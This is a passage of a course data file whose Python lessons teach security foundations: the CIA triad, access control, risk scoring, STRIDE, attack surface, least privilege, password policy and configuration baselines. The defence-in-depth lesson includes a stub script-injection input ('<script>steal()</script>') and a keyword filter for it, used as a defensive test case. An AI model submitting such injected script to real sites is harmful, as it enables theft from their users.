Attacker changes prices in the product database      breaks integrity
Website down for six hours after a traffic flood     breaks availability
Ransomware encrypts files and leaks copies online    breaks availability, confidentiality
Laptop with an unencrypted disk stolen from a car    breaks confidentiality
Bank transfer amount altered in transit              breaks integrity

confidentiality  affected in 3 incident(s)
integrity        affected in 2 incident(s)
availability     affected in 2 incident(s)`,
    algorithmExplanation: "Security protects three properties. Confidentiality: information is seen only by those allowed to see it. Integrity: information and systems are changed only in authorised ways. Availability: systems and data are there when needed. Naming which property an incident breaks tells you which controls failed and which to strengthen — encryption and access control for confidentiality, hashing, signatures and change control for integrity, redundancy and capacity for availability. Many real incidents break more than one; ransomware that also leaks data hits availability and confidentiality.",
    steps: [
        { line: 1, text: "Six incidents, each tagged with the properties it breaks." },
        { line: 11, text: "Walk through every incident." },
        { line: 13, text: "Count how often each property is affected." },
        { line: 14, text: "Ransomware with a data leak breaks two properties at once." },
        { line: 17, text: "A summary shows which property this organisation struggles to protect." },
    ],
    challenge: {
        title: "Map Controls to Properties",
        difficulty: "Beginner",
        description: "For each incident, add the one control that would most directly have prevented it (for example 'disk encryption' for the stolen laptop) and print incidents grouped by the property the control protects.",
        hint: "Store each incident as a dict with description, broken and control keys, then group with a dict of lists."
    }
},
{
    id: 2202,
    order: 865.002,
    title: "Authentication, Authorization and Accounting",
    category: "cyber-security",
    tag: "Security Foundations • Principles",
    description: "Separate the three questions every secure system asks — who are you, what may you do, what did you do — by processing a sequence of requests against users, permissions and an audit log.",
    concepts: ["authentication", "authorization", "accounting", "audit trail"],
    codeExample: `import hashlib

USERS = {"sara": hashlib.sha256(b"salted:correct-horse").hexdigest(),
         "omar": hashlib.sha256(b"salted:blue-river").hexdigest()}
PERMISSIONS = {"sara": {"read_reports", "export_reports"}, "omar": {"read_reports"}}
audit = []

def authenticate(user, password):
    expected = USERS.get(user)
    return expected == hashlib.sha256(f"salted:{password}".encode()).hexdigest()

def handle(user, password, action):
    if not authenticate(user, password):
        outcome = "denied: authentication failed"
    elif action not in PERMISSIONS.get(user, set()):
        outcome = "denied: not authorised"
    else:
        outcome = "allowed"
    audit.append((user, action, outcome))
    return outcome

requests = [("sara", "correct-horse", "export_reports"), ("omar", "blue-river", "export_reports"),
            ("omar", "wrong-guess", "read_reports"), ("omar", "blue-river", "read_reports")]
for user, password, action in requests:
    print(f"{user:<5} {action:<15} -> {handle(user, password, action)}")

print()
print("audit log:")
for entry in audit:
    print("  ", entry)`,
    output: `sara  export_reports  -> allowed
omar  export_reports  -> denied: not authorised
omar  read_reports    -> denied: authentication failed
omar  read_reports    -> allowed

audit log:
   ('sara', 'export_reports', 'allowed')
   ('omar', 'export_reports', 'denied: not authorised')
   ('omar', 'read_reports', 'denied: authentication failed')
   ('omar', 'read_reports', 'allowed')`,
    algorithmExplanation: "Authentication proves identity: the user shows something only they should have, such as a password. Authorization decides what that identity may do. Accounting records what happened, so actions can be reviewed and attributed later. Keeping the three separate makes systems easier to reason about: a correct password does not grant every action, and every request — allowed or denied — leaves a trace. (The password hashing here is deliberately simplified; the Cryptography Foundations module shows how passwords should really be stored.)",
    steps: [
        { line: 3, text: "Stored credentials: hashes of passwords, never the passwords themselves." },
        { line: 5, text: "What each user may do, independent of how they sign in." },
        { line: 8, text: "Authentication: does the password hash match the stored one?" },
        { line: 15, text: "Authorization: a correctly signed-in user can still be refused an action." },
        { line: 19, text: "Accounting: every request is recorded, whatever the outcome." },
        { line: 28, text: "The log shows Omar's failed login and his refused export — both attributable." },
    ],
    challenge: {
        title: "Lock After Failures",
        difficulty: "Beginner",
        description: "Add accounting-driven protection: after three failed authentications for the same user in the audit log, refuse further attempts with 'denied: account locked'.",
        hint: "Count audit entries whose user matches and whose outcome is the authentication failure before checking the password."
    }
},
{
    id: 2203,
    order: 865.003,
    title: "Threats, Vulnerabilities and Risk",
    category: "cyber-security",
    tag: "Security Foundations • Risk",
    description: "Build a small risk register: score each threat–vulnerability pair by likelihood and impact, rank the risks, and decide which to treat first.",
    concepts: ["threat", "vulnerability", "risk", "risk register"],
    codeExample: `LEVELS = {1: "low", 2: "medium", 3: "high"}

entries = [  # threat, weakness it exploits, likelihood (1-3), impact (1-3)
    ("Credential stuffing", "No login rate limit", 3, 3),
    ("Laptop theft", "Unencrypted disks", 2, 3),
    ("Phishing", "No MFA for staff email", 3, 2),
    ("Flood", "Server room in basement", 1, 3),
    ("Insider misuse", "Shared admin account", 1, 2),
]
register = [{"threat": t, "weakness": w, "likelihood": lk, "impact": im}
            for t, w, lk, im in entries]

for risk in register:
    risk["score"] = risk["likelihood"] * risk["impact"]

def treatment(score):
    return "treat now" if score >= 6 else "plan treatment" if score >= 3 else "accept and monitor"

print("score  likelihood impact  risk")
for risk in sorted(register, key=lambda r: -r["score"]):
    print(f"{risk['score']:>5}  {LEVELS[risk['likelihood']]:<10} {LEVELS[risk['impact']]:<6}  "
          f"{risk['threat']} via: {risk['weakness']} -> {treatment(risk['score'])}")`,
    output: `score  likelihood impact  risk
    9  high       high    Credential stuffing via: No login rate limit -> treat now
    6  medium     high    Laptop theft via: Unencrypted disks -> treat now
    6  high       medium  Phishing via: No MFA for staff email -> treat now
    3  low        high    Flood via: Server room in basement -> plan treatment
    2  low        medium  Insider misuse via: Shared admin account -> accept and monitor`,
    algorithmExplanation: "A threat is something that could cause harm (a phishing campaign); a vulnerability is a weakness it could exploit (no multi-factor authentication); risk combines how likely that is with how bad it would be. A risk register records each pair with a likelihood and impact score, and ranking by their product tells you where to spend limited effort first. Scores on a three-point scale are coarse by design: the value is in making assumptions explicit and comparable, not in false precision. Each risk gets a decision — treat, transfer, avoid or accept.",
    steps: [
        { line: 3, text: "Each entry pairs a threat with the vulnerability (weakness) it would exploit." },
        { line: 14, text: "Risk score: likelihood times impact, from 1 to 9." },
        { line: 16, text: "Turn a score into a decision using thresholds agreed in advance." },
        { line: 20, text: "Rank risks from highest to lowest." },
        { line: 21, text: "Credential stuffing against an unlimited login form tops the list." },
    ],
    challenge: {
        title: "Residual Risk",
        difficulty: "Beginner",
        description: "Add a 'control' and a 'reduced_likelihood' to the top two risks (for example rate limiting reduces likelihood to 1) and print the residual score after the control next to the original.",
        hint: "Residual score = reduced_likelihood × impact; print both scores in the same row."
    }
},
{
    id: 2204,
    order: 865.004,
    title: "Security Controls",
    category: "cyber-security",
    tag: "Security Foundations • Controls",
    description: "Classify controls by what they do — prevent, detect or correct — and by how they are implemented, then find gaps in a company's control set.",
    concepts: ["preventive controls", "detective controls", "corrective controls", "control gaps"],
    codeExample: `controls = [
    ("Multi-factor authentication", "preventive", "technical"),
    ("Firewall default-deny policy", "preventive", "technical"),
    ("Security awareness training", "preventive", "administrative"),
    ("Log monitoring alerts", "detective", "technical"),
    ("Door access badges", "preventive", "physical"),
    ("CCTV in server room", "detective", "physical"),
    ("Backups restored weekly", "corrective", "technical"),
]

matrix = {}
for name, function, kind in controls:
    matrix.setdefault((function, kind), []).append(name)

functions = ["preventive", "detective", "corrective"]
kinds = ["administrative", "technical", "physical"]
print(f"{'':<12}" + "".join(f"{k:<16}" for k in kinds))
for f in functions:
    cells = [str(len(matrix.get((f, k), []))) for k in kinds]
    print(f"{f:<12}" + "".join(f"{c:<16}" for c in cells))

gaps = [(f, k) for f in functions for k in kinds if (f, k) not in matrix]
print()
print("empty cells:", ", ".join(f"{f}/{k}" for f, k in gaps))`,
    output: `            administrative  technical       physical        
preventive  1               2               1               
detective   0               1               1               
corrective  0               1               0               

empty cells: detective/administrative, corrective/administrative, corrective/physical`,
    algorithmExplanation: "Controls reduce risk, and a balanced set covers three functions: preventive controls stop incidents (MFA, firewalls), detective controls notice them (monitoring, CCTV), and corrective controls recover from them (backups, incident procedures). Each can be administrative (policies, training), technical (software and configuration) or physical (locks, badges). Laying controls out in a matrix exposes gaps: an organisation that only prevents has no way of knowing when prevention fails. Not every cell must be filled, but every empty cell should be a deliberate decision.",
    steps: [
        { line: 1, text: "Each control has a function (what it does) and a kind (how it is implemented)." },
        { line: 13, text: "Group the controls into cells of a function × kind matrix." },
        { line: 18, text: "Print how many controls fall in each cell." },
        { line: 22, text: "List the empty cells." },
        { line: 24, text: "No administrative detection (for example access reviews) and no corrective process beyond backups." },
    ],
    challenge: {
        title: "Fill the Gaps",
        difficulty: "Beginner",
        description: "Propose one control for each empty cell (for example 'quarterly access review' for detective/administrative), add them, and re-run until no empty cells remain.",
        hint: "Append tuples to controls and rebuild the matrix; the gaps list should become empty."
    }
},
{
    id: 2205,
    order: 865.005,
    title: "Threat Modelling with STRIDE",
    category: "cyber-security",
    tag: "Security Foundations • Threat Modelling",
    description: "Apply the STRIDE categories to each component of a login flow, list concrete threats and their mitigations, and see which components need the most attention.",
    concepts: ["threat modelling", "STRIDE", "data flow", "mitigations"],
    codeExample: `STRIDE = {
    "S": "Spoofing identity", "T": "Tampering with data", "R": "Repudiation",
    "I": "Information disclosure", "D": "Denial of service", "E": "Elevation of privilege",
}
threats = [
    ("browser -> login API", "S", "Stolen passwords replayed", "MFA and rate limiting"),
    ("browser -> login API", "I", "Credentials sent in clear text", "HTTPS everywhere, HSTS"),
    ("login API", "D", "Login endpoint flooded", "Rate limits and upstream protection"),
    ("login API", "R", "User denies making a change", "Signed, tamper-evident audit log"),
    ("session store", "T", "Session token forged or altered", "Random tokens, server-side state"),
    ("session store", "E", "Normal user gains admin session", "Role checks on every request"),
    ("user database", "I", "Password hashes leaked", "Slow salted hashing, least-privilege DB"),
]

by_component = {}
for component, letter, threat, mitigation in threats:
    by_component.setdefault(component, []).append((letter, threat, mitigation))

for component, items in by_component.items():
    print(f"{component}  ({len(items)} threat(s))")
    for letter, threat, mitigation in items:
        print(f"  [{letter}] {STRIDE[letter]}: {threat}\\n      -> {mitigation}")

missing = sorted(set(STRIDE) - {t[1] for t in threats})
print("\\nSTRIDE categories not yet considered:", missing or "none")`,
    output: `browser -> login API  (2 threat(s))
  [S] Spoofing identity: Stolen passwords replayed
      -> MFA and rate limiting
  [I] Information disclosure: Credentials sent in clear text
      -> HTTPS everywhere, HSTS
login API  (2 threat(s))
  [D] Denial of service: Login endpoint flooded
      -> Rate limits and upstream protection
  [R] Repudiation: User denies making a change
      -> Signed, tamper-evident audit log
session store  (2 threat(s))
  [T] Tampering with data: Session token forged or altered
      -> Random tokens, server-side state
  [E] Elevation of privilege: Normal user gains admin session
      -> Role checks on every request
user database  (1 threat(s))
  [I] Information disclosure: Password hashes leaked
      -> Slow salted hashing, least-privilege DB

STRIDE categories not yet considered: none`,
    algorithmExplanation: "Threat modelling asks, before code is written or deployed, 'what could go wrong?' STRIDE is a checklist of six threat types — Spoofing, Tampering, Repudiation, Information disclosure, Denial of service and Elevation of privilege — applied to each component and data flow of a system. Each threat is written as a concrete sentence and paired with a mitigation. Checking which categories were never considered is a cheap way to find blind spots. The output of a threat model is a set of design decisions and tests, not a document to file away.",
    steps: [
        { line: 1, text: "The six STRIDE categories." },
        { line: 5, text: "Concrete threats for each part of a login flow, each with a mitigation." },
        { line: 17, text: "Group the threats by component." },
        { line: 19, text: "Review component by component, as a design review would." },
        { line: 24, text: "Check which STRIDE categories have not been applied anywhere." },
    ],
    challenge: {
        title: "Model a File Upload",
        difficulty: "Intermediate",
        description: "Add a 'file upload API' component with at least three STRIDE threats and mitigations (think of oversized files, malicious content and overwriting other users' files).",
        hint: "Tampering (overwrite), Denial of service (huge files) and Elevation of privilege (executable uploads) are good starting points."
    }
},
{
    id: 2206,
    order: 865.006,
    title: "Mapping the Attack Surface",
    category: "cyber-security",
    tag: "Security Foundations • Exposure",
    description: "Turn a service inventory into an attack-surface summary: what is reachable from the internet, what requires no authentication, and which entry points deserve review first.",
    concepts: ["attack surface", "entry points", "exposure", "inventory"],
    codeExample: `services = [
    {"name": "public website", "port": 443, "internet": True, "auth": False, "data": False},
    {"name": "customer API", "port": 443, "internet": True, "auth": True, "data": True},
    {"name": "admin panel", "port": 8443, "internet": True, "auth": True, "data": True},
    {"name": "metrics dashboard", "port": 3000, "internet": True, "auth": False, "data": True},
    {"name": "database", "port": 5432, "internet": False, "auth": True, "data": True},
    {"name": "SSH", "port": 22, "internet": True, "auth": True, "data": False},
]

def exposure(s):
    score = 3 if s["internet"] else 0
    score += 3 if not s["auth"] else 0
    score += 2 if s["data"] else 0
    return score

exposed = [s for s in services if s["internet"]]
print(f"{len(exposed)} of {len(services)} services reachable from the internet")
print()
for s in sorted(services, key=lambda s: -exposure(s)):
    reasons = [label for label, flag in (("internet-facing", s["internet"]),
               ("no authentication", not s["auth"]), ("handles data", s["data"])) if flag]
    print(f"{exposure(s):>2}  {s['name']:<18} port {s['port']:<5} {', '.join(reasons)}")`,
    output: `5 of 6 services reachable from the internet

 8  metrics dashboard  port 3000  internet-facing, no authentication, handles data
 6  public website     port 443   internet-facing, no authentication
 5  customer API       port 443   internet-facing, handles data
 5  admin panel        port 8443  internet-facing, handles data
 3  SSH                port 22    internet-facing
 2  database           port 5432  handles data`,
    algorithmExplanation: "The attack surface is every point where an attacker can try to interact with a system: exposed services, APIs, forms, file uploads, and the people who can be phished. You cannot defend what you do not know exists, so the first step is an inventory. Ranking entry points by simple exposure factors — internet-facing, unauthenticated, handling sensitive data — shows where to look first. Here a metrics dashboard that nobody meant to publish is reachable by anyone and shows internal data: exactly the kind of forgotten asset that causes breaches. Reducing the surface (closing it, or putting it behind a VPN) is often the best fix.",
    steps: [
        { line: 1, text: "An inventory of services with three exposure facts each." },
        { line: 10, text: "A simple score: internet-facing and unauthenticated weigh most." },
        { line: 16, text: "Five of six services are reachable from the internet." },
        { line: 20, text: "Explain each score so the ranking can be discussed and challenged." },
        { line: 22, text: "The unauthenticated metrics dashboard ranks as the most urgent review." },
    ],
    challenge: {
        title: "Shrink the Surface",
        difficulty: "Intermediate",
        description: "Decide which services should not be internet-facing at all, set internet to False for them, and print the new count of exposed services and the total exposure score before and after.",
        hint: "Admin panels, dashboards and SSH are usually better reached through a VPN or bastion host than from the whole internet."
    }
},
{
    id: 2207,
    order: 865.007,
    title: "Defence in Depth",
    category: "cyber-security",
    tag: "Security Foundations • Principles",
    description: "Pass requests through several independent layers of checks and see that an attack slipping past one layer is still stopped by another.",
    concepts: ["defence in depth", "layered security", "independent controls", "single point of failure"],
    codeExample: `BLOCKED_IPS = {"203.0.113.9"}
VALID_TOKENS = {"tok-sara": "sara", "tok-omar": "omar"}
ALLOWED = {"sara": {"GET /reports", "POST /reports"}, "omar": {"GET /reports"}}

def network_layer(req):
    return req["ip"] not in BLOCKED_IPS

def auth_layer(req):
    return req["token"] in VALID_TOKENS

def permission_layer(req):
    user = VALID_TOKENS.get(req["token"])
    return f"{req['method']} {req['path']}" in ALLOWED.get(user, set())

def input_layer(req):
    return len(req.get("body", "")) <= 200 and "<script" not in req.get("body", "").lower()

LAYERS = [("network", network_layer), ("authentication", auth_layer),
          ("permission", permission_layer), ("input", input_layer)]

requests = [
    {"ip": "198.51.100.4", "token": "tok-sara", "method": "POST", "path": "/reports",
     "body": "Q3 sales"},
    {"ip": "203.0.113.9", "token": "tok-sara", "method": "GET", "path": "/reports"},
    {"ip": "198.51.100.7", "token": "tok-omar", "method": "POST", "path": "/reports", "body": "x"},
    {"ip": "198.51.100.4", "token": "tok-sara", "method": "POST", "path": "/reports",
     "body": "<script>steal()</script>"},
]
for req in requests:
    failed = next((name for name, check in LAYERS if not check(req)), None)
    print(f"{req['method']:<4} {req['path']} from {req['ip']:<13} ->",
          "allowed" if failed is None else f"stopped at {failed} layer")`,
    output: `POST /reports from 198.51.100.4  -> allowed
GET  /reports from 203.0.113.9   -> stopped at network layer
POST /reports from 198.51.100.7  -> stopped at permission layer
POST /reports from 198.51.100.4  -> stopped at input layer`,
    algorithmExplanation: "No single control is perfect: firewalls are misconfigured, passwords are phished, validation has gaps. Defence in depth stacks independent layers so that an attack must defeat all of them to succeed. Here a stolen but valid token still cannot perform actions its user is not permitted to, and a legitimate user still cannot submit a script payload. The layers must be genuinely independent — if every layer trusts the same flawed input, stacking them adds little.",
    steps: [
        { line: 5, text: "Layer 1: block known-bad sources." },
        { line: 8, text: "Layer 2: require a valid token." },
        { line: 11, text: "Layer 3: the token's user must be allowed this exact action." },
        { line: 15, text: "Layer 4: reject oversized or script-bearing input." },
        { line: 30, text: "Find the first layer that rejects the request, if any." },
        { line: 31, text: "Each attack is stopped by a different layer; only the legitimate request passes." },
    ],
    challenge: {
        title: "Remove a Layer",
        difficulty: "Intermediate",
        description: "Delete the permission layer from LAYERS and re-run. Which request now succeeds that should not, and which remaining layer could have caught it if designed differently?",
        hint: "Omar's POST relies entirely on the permission check; authentication alone cannot tell what he is allowed to do."
    }
},
{
    id: 2208,
    order: 865.008,
    title: "Least Privilege",
    category: "cyber-security",
    tag: "Security Foundations • Access",
    description: "Compare the permissions users hold with the permissions they actually used over 90 days, and produce a least-privilege review of what to remove.",
    concepts: ["least privilege", "permission creep", "access review", "entitlements"],
    codeExample: `granted = {
    "sara": {"reports:read", "reports:write", "billing:read", "admin:users"},
    "omar": {"reports:read", "billing:read", "billing:refund"},
    "lina": {"reports:read", "reports:write", "billing:refund", "admin:users", "admin:config"},
}
used_last_90_days = {
    "sara": {"reports:read", "reports:write"},
    "omar": {"reports:read", "billing:read", "billing:refund"},
    "lina": {"reports:read"},
}
SENSITIVE_PREFIXES = ("admin:", "billing:refund")

print("user   unused permissions (candidates for removal)")
total_unused = 0
for user, perms in granted.items():
    unused = sorted(perms - used_last_90_days.get(user, set()))
    total_unused += len(unused)
    flagged = [p + " (sensitive)" if p.startswith(SENSITIVE_PREFIXES) else p for p in unused]
    print(f"{user:<6} {', '.join(flagged) or '-'}")

total = sum(len(p) for p in granted.values())
print()
print(f"{total_unused} of {total} granted permissions were not used in 90 days")`,
    output: `user   unused permissions (candidates for removal)
sara   admin:users (sensitive), billing:read
omar   -
lina   admin:config (sensitive), admin:users (sensitive), billing:refund (sensitive), reports:write

6 of 12 granted permissions were not used in 90 days`,
    algorithmExplanation: "Least privilege means every user, service and program has only the access it needs for its job — nothing more. Over time permissions accumulate (permission creep): people change roles, projects end, emergency access is never revoked. Comparing granted permissions with those actually used over a period gives concrete removal candidates, and sensitive ones such as administration or refunds deserve priority. Unused access is pure risk: it adds nothing to the user's work but everything to the damage a compromised account can do.",
    steps: [
        { line: 1, text: "What each user is allowed to do." },
        { line: 6, text: "What each user actually did in the last 90 days, from logs." },
        { line: 16, text: "Set difference: permissions held but never used." },
        { line: 18, text: "Mark sensitive permissions so reviewers deal with them first." },
        { line: 23, text: "Half of all granted access was unused — Lina holds admin rights she never exercised." },
    ],
    challenge: {
        title: "Just-in-Time Access",
        difficulty: "Intermediate",
        description: "Instead of permanent admin rights, model a grant that expires: store (permission, expires_day) pairs and write has_permission(user, perm, today) that ignores expired grants.",
        hint: "Keep grants as a dict of user -> {perm: expiry_day} and compare expiry_day with today."
    }
},
{
    id: 2209,
    order: 865.009,
    title: "Security Policy as Code",
    category: "cyber-security",
    tag: "Security Foundations • Policy",
    description: "Express a password policy as data, check candidate passwords against every rule, and report all failures at once with messages a user can act on.",
    concepts: ["security policy", "password policy", "validation", "usable security"],
    codeExample: `import re

POLICY = {
    "min_length": 12,
    "banned": {"password123", "qwertyuiop12", "letmein12345"},
    "no_username": True,
    "max_repeat": 3,
}

def check(password, username):
    problems = []
    if len(password) < POLICY["min_length"]:
        problems.append(f"use at least {POLICY['min_length']} characters")
    if password.lower() in POLICY["banned"]:
        problems.append("this password appears in breach lists")
    if POLICY["no_username"] and username.lower() in password.lower():
        problems.append("do not include your username")
    if re.search(r"(.)\\1{%d,}" % POLICY["max_repeat"], password):
        problems.append(f"avoid repeating a character more than {POLICY['max_repeat']} times")
    return problems

candidates = [("sara", "Sara2026!"), ("sara", "password123"), ("omar", "omar-likes-tea-2026"),
              ("lina", "aaaaaa-tiger-lake"), ("lina", "river maple lantern 7")]
for user, pw in candidates:
    problems = check(pw, user)
    print(f"{pw!r:<24} {'OK' if not problems else '; '.join(problems)}")`,
    output: `'Sara2026!'              use at least 12 characters; do not include your username
'password123'            use at least 12 characters; this password appears in breach lists
'omar-likes-tea-2026'    do not include your username
'aaaaaa-tiger-lake'      avoid repeating a character more than 3 times
'river maple lantern 7'  OK`,
    algorithmExplanation: "A policy written only in a document is applied inconsistently; the same policy expressed as data and code is applied identically everywhere and can be tested. Modern password guidance, such as NIST's, favours length and checks against known-breached passwords over forced complexity rules and regular expiry, which tend to produce predictable patterns. Report every failure at once, in plain language, so users can fix their choice in one go. Long passphrases such as four random words are both strong and memorable.",
    steps: [
        { line: 3, text: "The policy as data: easy to review, version and change." },
        { line: 12, text: "Length is the strongest single factor." },
        { line: 14, text: "Reject passwords known from breach lists (a real system checks millions)." },
        { line: 16, text: "A password containing the username is easy to guess." },
        { line: 18, text: "Long runs of one character add length without adding strength." },
        { line: 26, text: "Every problem is reported together; the four-word passphrase passes." },
    ],
    challenge: {
        title: "Estimate Guessing Effort",
        difficulty: "Intermediate",
        description: "Add a rough entropy estimate: log2(alphabet_size) × length, where the alphabet size depends on which character classes appear. Print it for each candidate and discuss why it overrates 'Sara2026!'.",
        hint: "Patterns like Name + Year + ! are guessed early by real attackers, whatever the character-class maths says."
    }
},
{
    id: 2210,
    order: 865.01,
    title: "Data Classification and Handling",
    category: "cyber-security",
    tag: "Security Foundations • Data",
    description: "Classify data assets by sensitivity, derive the handling rules each class requires, and flag assets whose current handling breaks those rules.",
    concepts: ["data classification", "handling rules", "sensitivity", "compliance"],
    codeExample: `RULES = {
    "public":       {"encrypt_at_rest": False, "external_sharing": True, "retention_days": None},
    "internal":     {"encrypt_at_rest": False, "external_sharing": False, "retention_days": 1825},
    "confidential": {"encrypt_at_rest": True, "external_sharing": False, "retention_days": 1095},
    "restricted":   {"encrypt_at_rest": True, "external_sharing": False, "retention_days": 365},
}
assets = [
    {"name": "product brochure", "class": "public", "encrypted": False, "shared": True, "age": 900},
    {"name": "staff handbook", "class": "internal", "encrypted": False, "shared": False,
     "age": 400},
    {"name": "customer contracts", "class": "confidential", "encrypted": False, "shared": False,
     "age": 200},
    {"name": "payroll export", "class": "restricted", "encrypted": True, "shared": True, "age": 30},
    {"name": "old HR case files", "class": "restricted", "encrypted": True, "shared": False,
     "age": 800},
]

for asset in assets:
    rule = RULES[asset["class"]]
    issues = []
    if rule["encrypt_at_rest"] and not asset["encrypted"]:
        issues.append("must be encrypted at rest")
    if asset["shared"] and not rule["external_sharing"]:
        issues.append("shared externally but not allowed")
    if rule["retention_days"] and asset["age"] > rule["retention_days"]:
        issues.append(f"older than {rule['retention_days']}-day retention")
    print(f"{asset['name']:<20} [{asset['class']:<12}] {', '.join(issues) or 'compliant'}")`,
    output: `product brochure     [public      ] compliant
staff handbook       [internal    ] compliant
customer contracts   [confidential] must be encrypted at rest
payroll export       [restricted  ] shared externally but not allowed
old HR case files    [restricted  ] older than 365-day retention`,
    algorithmExplanation: "Not all data needs the same protection. A classification scheme — commonly public, internal, confidential and restricted — assigns each data asset a label, and each label carries handling rules: encryption, who it may be shared with, how long it may be kept. Once rules are attached to labels, compliance becomes a mechanical check rather than a judgement made afresh for every file. The hardest part in practice is keeping the inventory and labels accurate; the checks themselves are simple.",
    steps: [
        { line: 1, text: "Each classification carries its own handling rules." },
        { line: 7, text: "An inventory of data assets with their label and current handling." },
        { line: 19, text: "Look up the rules that apply to this asset's label." },
        { line: 21, text: "Confidential contracts stored unencrypted break the rules." },
        { line: 23, text: "A restricted payroll export has been shared externally." },
        { line: 25, text: "Old HR case files are kept longer than their retention period allows." },
    ],
    challenge: {
        title: "Unlabelled Assets",
        difficulty: "Intermediate",
        description: "Add two assets with no 'class' key. Treat unlabelled data as 'confidential' by default (a secure default) and report them as 'unlabelled — treated as confidential'.",
        hint: "Use asset.get('class') and fall back to 'confidential' when it is missing, noting the default in the output."
    }
},
{
    id: 2211,
    order: 865.011,
    title: "Secure Defaults and Configuration Baselines",
    category: "cyber-security",
    tag: "Security Foundations • Configuration",
    description: "Audit a service configuration against a security baseline, list each deviation with its risk, and produce the minimal changes needed to comply.",
    concepts: ["secure defaults", "configuration baseline", "hardening", "drift"],
    codeExample: `BASELINE = {
    "debug_mode": (False, "high", "exposes stack traces and internal details"),
    "tls_min_version": ("1.2", "high", "older TLS versions have known weaknesses"),
    "session_timeout_minutes": (30, "medium", "long sessions widen the window for hijacking"),
    "directory_listing": (False, "medium", "reveals file names and structure"),
    "admin_default_password": (False, "critical", "default credentials are publicly known"),
    "server_header": ("hidden", "low", "version banners help attackers pick exploits"),
}
current = {
    "debug_mode": True, "tls_min_version": "1.0", "session_timeout_minutes": 30,
    "directory_listing": False, "admin_default_password": True, "server_header": "nginx/1.18.0",
}
ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3}

deviations = []
for key, (expected, severity, why) in BASELINE.items():
    if current.get(key) != expected:
        deviations.append((severity, key, current.get(key), expected, why))

for severity, key, actual, expected, why in sorted(deviations, key=lambda d: ORDER[d[0]]):
    print(f"[{severity:<8}] {key}: {actual!r} -> {expected!r}  ({why})")
compliant = len(BASELINE) - len(deviations)
print(f"\\n{compliant}/{len(BASELINE)} settings match the baseline")`,
    output: `[critical] admin_default_password: True -> False  (default credentials are publicly known)
[high    ] debug_mode: True -> False  (exposes stack traces and internal details)
[high    ] tls_min_version: '1.0' -> '1.2'  (older TLS versions have known weaknesses)
[low     ] server_header: 'nginx/1.18.0' -> 'hidden'  (version banners help attackers pick exploits)

2/6 settings match the baseline`,
    algorithmExplanation: "Many breaches start with a configuration nobody changed: debug mode left on, a default admin password, an old TLS version still accepted. A baseline records the required secure value for each setting and why it matters; auditing a system against it finds deviations (drift) mechanically, and sorting by severity tells you what to fix first. Good products ship with secure defaults so that doing nothing is safe — when they do not, the baseline is how you compensate.",
    steps: [
        { line: 1, text: "The required value, severity and rationale for each setting." },
        { line: 9, text: "The configuration actually running on the server." },
        { line: 17, text: "Any difference from the baseline is a deviation." },
        { line: 20, text: "Fix the most severe deviations first." },
        { line: 21, text: "A default admin password is critical; the version banner is a low-severity leak." },
        { line: 22, text: "Only two of six settings currently match the baseline." },
    ],
    challenge: {
        title: "Generate the Fix",
        difficulty: "Intermediate",
        description: "Produce a corrected configuration dict that keeps every compliant value and replaces each deviation with the baseline value, then re-run the audit on it to prove it is fully compliant.",
        hint: "Build fixed = {**current} and overwrite keys from the deviations list."
    }
},
{
    id: 2212,
    order: 865.012,
    title: "Mini Project: A Risk Assessment Report",
    category: "cyber-security",
    tag: "Security Foundations • Project",
    description: "Combine the module into a short risk assessment for a small online shop: inventory, exposure, risks with scores, recommended controls and an executive summary.",
    concepts: ["risk assessment", "reporting", "prioritisation", "recommendations"],
    codeExample: `shop = {
    "assets": ["customer database", "payment page", "admin panel", "staff laptops"],
    "findings": [
        {"asset": "admin panel", "issue": "reachable from the internet without MFA",
         "likelihood": 3, "impact": 3, "control": "require MFA and restrict to VPN"},
        {"asset": "customer database", "issue": "nightly backups never tested",
         "likelihood": 2, "impact": 3, "control": "monthly restore test"},
        {"asset": "staff laptops", "issue": "disk encryption disabled on 3 of 8",
         "likelihood": 2, "impact": 2, "control": "enforce full-disk encryption"},
        {"asset": "payment page", "issue": "third-party script loaded without integrity check",
         "likelihood": 1, "impact": 3, "control": "add Subresource Integrity and a CSP"},
    ],
}

for f in shop["findings"]:
    f["score"] = f["likelihood"] * f["impact"]
ranked = sorted(shop["findings"], key=lambda f: -f["score"])

print("RISK ASSESSMENT - Example Online Shop")
print("=" * 38)
high = [f for f in ranked if f["score"] >= 6]
print(f"Summary: {len(ranked)} findings, {len(high)} high priority.")
print(f"Most urgent: {ranked[0]['asset']} - {ranked[0]['issue']}.")
print()
for n, f in enumerate(ranked, 1):
    level = "HIGH" if f["score"] >= 6 else "MEDIUM" if f["score"] >= 3 else "LOW"
    print(f"{n}. [{level} {f['score']}] {f['asset']}: {f['issue']}")
    print(f"   Recommendation: {f['control']}")`,
    output: `RISK ASSESSMENT - Example Online Shop
======================================
Summary: 4 findings, 2 high priority.
Most urgent: admin panel - reachable from the internet without MFA.

1. [HIGH 9] admin panel: reachable from the internet without MFA
   Recommendation: require MFA and restrict to VPN
2. [HIGH 6] customer database: nightly backups never tested
   Recommendation: monthly restore test
3. [MEDIUM 4] staff laptops: disk encryption disabled on 3 of 8
   Recommendation: enforce full-disk encryption
4. [MEDIUM 3] payment page: third-party script loaded without integrity check
   Recommendation: add Subresource Integrity and a CSP`,
    algorithmExplanation: "A risk assessment is only useful if decision-makers read and act on it. This mini project turns the module's building blocks — an asset inventory, likelihood and impact scores, and controls — into a report with an executive summary first (how many findings, which is most urgent) and then ranked findings, each with a concrete recommendation. Keep the report short, specific and ranked: 'enable MFA on the admin panel' can be approved and done this week, while 'improve security posture' cannot.",
    steps: [
        { line: 1, text: "The assessment's inputs: assets and findings, each with scores and a proposed control." },
        { line: 16, text: "Score each finding by likelihood times impact." },
        { line: 17, text: "Rank findings so the report leads with what matters most." },
        { line: 22, text: "The executive summary: two numbers and the single most urgent item." },
        { line: 26, text: "Translate scores into the priority labels readers expect." },
        { line: 28, text: "Every finding ends with an action someone can own." },
    ],
    challenge: {
        title: "Owners and Deadlines",
        difficulty: "Intermediate",
        description: "Add an 'owner' and a 'due_days' field to each finding (high priority within 7 days, medium within 30, low within 90) and print an action plan table sorted by due date.",
        hint: "Derive due_days from the level, then sort the findings by due_days and print owner, action and due date."
    }
},
/* ── end of cy_01_foundations ── */

/* ── expansion: cy_02_networking ────────────────────────────────────────────
   Networking for Security: addressing, ports, TCP, DNS, HTTP, TLS, segmentation and flow logs.
   Placed before lesson #866 by `order`; ids 2213–2224. Output recorded from a real run. */
{
    id: 2213,
    order: 865.013,
    title: "IP Addresses and Subnets",
